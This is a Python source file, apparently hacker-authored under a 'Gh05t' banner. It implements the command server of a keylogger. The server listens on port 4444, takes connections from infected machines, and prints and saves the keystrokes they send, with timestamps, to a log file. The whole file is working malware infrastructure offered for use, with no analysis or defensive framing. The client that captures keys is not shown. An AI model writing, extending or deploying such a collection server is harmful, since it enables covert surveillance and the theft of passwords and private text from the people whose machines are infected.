# ======== CREATED BY Gh05t ========

CYAN = "\033[96m"
GREEN = "\033[92m"
RESET = "\033[0m"

banner = f"""
{CYAN}==============================================
{GREEN}           CREATED BY Gh05t
{CYAN}=============================================={RESET}
"""

print(banner)
import socket
import threading
import time
from datetime import datetime
import os
import time
import sys
LOG_FILE = "keystrokes.log"

def handle_client(client_socket, address):
    print(f"[+] Connection from {address[0]}:{address[1]}")
    client_socket.send(b"[*] Keylogger Server Connected\n")
    
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"\n{'='*50}\n")
        f.write(f"New Connection: {address[0]}:{address[1]} at {datetime.now()}\n")
        f.write(f"{'='*50}\n")
    
    while True:
        try:
            data = client_socket.recv(4096)
            if not data:
                break
            
            decoded = data.decode('utf-8', errors='ignore')
            
            # Print to console
            print(decoded, end='', flush=True)
            
            # Save to file with timestamp
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                f.write(f"[{timestamp}] {decoded}")
                
        except Exception as e:
            print(f"[-] Error: {e}")
            break
    
    print(f"[-] Connection closed: {address[0]}:{address[1]}")
    client_socket.close()

def start_server(host='0.0.0.0', port=4444):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        server.bind((host, port))
        server.listen(5)
        print(f"[*] Persistent Keylogger Server started on {host}:{port}")
        print(f"[*] Logging to file: {LOG_FILE}")
        print("[*] Waiting for connections...\n")
        
        while True:
            client_socket, address = server.accept()
            client_thread = threading.Thread(target=handle_client, args=(client_socket, address))
            client_thread.daemon = True
            client_thread.start()
            
    except KeyboardInterrupt:
        print("\n[*] Server shutting down...")
    except Exception as e:
        print(f"[-] Server error: {e}")
    finally:
        server.close()

if __name__ == "__main__":
    start_server()
